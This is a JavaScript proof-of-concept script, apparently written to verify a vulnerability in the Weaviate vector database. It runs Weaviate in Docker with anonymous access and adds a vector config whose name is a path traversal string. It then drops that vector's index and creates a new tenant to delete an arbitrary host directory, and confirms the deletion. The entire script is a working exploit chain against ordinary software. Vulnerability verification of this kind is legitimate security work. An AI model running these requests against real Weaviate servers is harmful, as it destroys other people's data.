import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const image =
  "semitechnologies/weaviate@sha256:e300d41faf1cff599b567b3120c658a5bb7edc7eef8334951316cafb2ae814c2";
const host =
  process.env.WEAVIATE_HOST ??
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ??
  "127.0.0.1";
const port = Number(process.env.WEAVIATE_PORT ?? 34510);
const containerName = `tla-verify-weaviate-${process.pid}`;
const workDir = mkdtempSync("/tmp/opencode/weaviate-repro-");
const victimRoot = join(workDir, "victim");
const importantFile = join(victimRoot, "important", "secret.txt");
const controlFile = join(victimRoot, "keep", "control.txt");

const cleanUp = () => {
  spawnSync("docker", ["rm", "-f", containerName], { stdio: "ignore" });
  rmSync(workDir, { recursive: true, force: true });
};

const docker = (args, options = {}) => {
  const result = spawnSync("docker", args, { encoding: "utf8", ...options });
  if (result.status !== 0) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

try {
  mkdirSync(join(victimRoot, "important"), { recursive: true });
  mkdirSync(join(victimRoot, "keep"), { recursive: true });
  writeFileSync(importantFile, "TOP SECRET\n");
  writeFileSync(controlFile, "control\n");

  const imageInfo = JSON.parse(docker(["image", "inspect", image, "--format", "{{json .}}"]));
  console.log(`image=${image} id=${imageInfo.Id} created=${imageInfo.Created}`);

  const run = spawnSync(
    "docker",
    [
      "run",
      "-d",
      "--name",
      containerName,
      "--hostname",
      "node1",
      "-p",
      `${host}:${port}:8080`,
      "-v",
      `${victimRoot}:/victim`,
      "-e",
      "AUTHENTICATION_ANONYMOUS_ACCESS_ENABLED=true",
      "-e",
      "DEFAULT_VECTORIZER_MODULE=none",
      "-e",
      "CLUSTER_HOSTNAME=node1",
      "-e",
      "PERSISTENCE_DATA_PATH=/var/lib/weaviate",
      "-e",
      "ENABLE_MODULES=",
      "-e",
      "DISABLE_TELEMETRY=true",
      image,
    ],
    { encoding: "utf8" },
  );
  if (run.status !== 0) throw new Error(run.stderr || run.stdout);

  let isReady = false;
  for (let attempt = 0; attempt < 90; attempt++) {
    try {
      const response = await fetch(`http://${host}:${port}/v1/.well-known/ready`);
      if (response.ok) {
        isReady = true;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  if (!isReady) throw new Error("Weaviate did not become ready");
  const uid = docker(["exec", containerName, "id", "-u"]);
  console.log(`weaviate listening=http://${host}:${port} ready=200 container_uid=${uid}`);

  const request = async (method, path, body) => {
    const response = await fetch(`http://${host}:${port}${path}`, {
      method,
      headers: body === undefined ? undefined : { "Content-Type": "application/json" },
      body: body === undefined ? undefined : JSON.stringify(body),
    });
    const text = await response.text();
    return { status: response.status, text };
  };

  const meta = await request("GET", "/v1/meta");
  console.log(`meta: status=${meta.status} version=${JSON.parse(meta.text).version}`);

  const createClass = await request("POST", "/v1/schema", {
    class: "VictimMT",
    multiTenancyConfig: { enabled: true },
    vectorConfig: {
      good: {
        vectorizer: { none: {} },
        vectorIndexType: "hnsw",
        vectorIndexConfig: { distance: "cosine" },
      },
    },
    properties: [{ name: "name", dataType: ["text"] }],
  });
  console.log(`create class VictimMT status=${createClass.status}`);

  const createTenant1 = await request("POST", "/v1/schema/VictimMT/tenants", [{ name: "tenant1" }]);
  console.log(`create tenant1 status=${createTenant1.status}`);

  const maliciousName = "../../../../../../../../victim/important";
  const schemaBefore = await request("GET", "/v1/schema/VictimMT");
  const classDefinition = JSON.parse(schemaBefore.text);
  classDefinition.vectorConfig[maliciousName] = {
    vectorizer: { none: {} },
    vectorIndexType: "hnsw",
    vectorIndexConfig: { distance: "cosine" },
  };
  const update = await request("PUT", "/v1/schema/VictimMT", classDefinition);
  const updateMessage = JSON.stringify(JSON.parse(update.text).error?.[0]?.message ?? "");
  console.log(
    `add malicious vector status=${update.status} invalid_physical_id_rejected=${updateMessage.includes("physical id")}`,
  );

  const schemaAfterPut = await request("GET", "/v1/schema/VictimMT");
  const vectorConfigAfterPut = Object.fromEntries(
    Object.entries(JSON.parse(schemaAfterPut.text).vectorConfig).map(([name, config]) => [
      name,
      config.vectorIndexType,
    ]),
  );
  console.log(`vectorConfig after PUT=${JSON.stringify(vectorConfigAfterPut)}`);

  const encodedName = encodeURIComponent(maliciousName);
  const drop = await request("DELETE", `/v1/schema/VictimMT/vectors/${encodedName}/index`);
  console.log(`drop malicious vector index status=${drop.status}`);

  const schemaAfterDrop = await request("GET", "/v1/schema/VictimMT");
  const vectorConfigAfterDrop = Object.fromEntries(
    Object.entries(JSON.parse(schemaAfterDrop.text).vectorConfig).map(([name, config]) => [
      name,
      config.vectorIndexType,
    ]),
  );
  console.log(`vectorConfig after DELETE=${JSON.stringify(vectorConfigAfterDrop)}`);

  const before = {
    importantSecret: existsSync(importantFile),
    importantDirectory: existsSync(join(victimRoot, "important")),
    keepControl: existsSync(controlFile),
  };
  console.log(
    `before tenant2: important_secret=${before.importantSecret} important_dir=${before.importantDirectory} keep_control=${before.keepControl}`,
  );

  const createTenant2 = await request("POST", "/v1/schema/VictimMT/tenants", [{ name: "tenant2" }]);
  console.log(`create tenant2 status=${createTenant2.status}`);

  for (let attempt = 0; attempt < 50 && existsSync(importantFile); attempt++) {
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  const after = {
    importantSecret: existsSync(importantFile),
    importantDirectory: existsSync(join(victimRoot, "important")),
    keepControl: existsSync(controlFile),
  };
  console.log(
    `after tenant2: important_secret=${after.importantSecret} important_dir=${after.importantDirectory} keep_control=${after.keepControl}`,
  );

  // docker logs writes the container's stderr; capture both streams.
  const logsBoth = spawnSync("docker", ["logs", containerName], { encoding: "utf8" });
  const allLogs = `${logsBoth.stdout}\n${logsBoth.stderr}`;
  console.log(
    `logs: marker_enqueue_failed=${allLogs.includes("marker applied but cleanup enqueue failed")} invalid_payload=${allLogs.includes("invalid target name")} shard_created=${allLogs.includes("Created shard victimmt_tenant2")}`,
  );

  const isDeleted =
    before.importantSecret &&
    !after.importantDirectory &&
    !after.importantSecret &&
    after.keepControl;
  console.log(
    isDeleted
      ? "RESULT: arbitrary /victim/important deleted; control preserved"
      : "RESULT: expected deletion did not occur",
  );
  cleanUp();
  process.exit(isDeleted ? 0 : 1);
} catch (error) {
  console.error(error);
  cleanUp();
  process.exit(1);
}
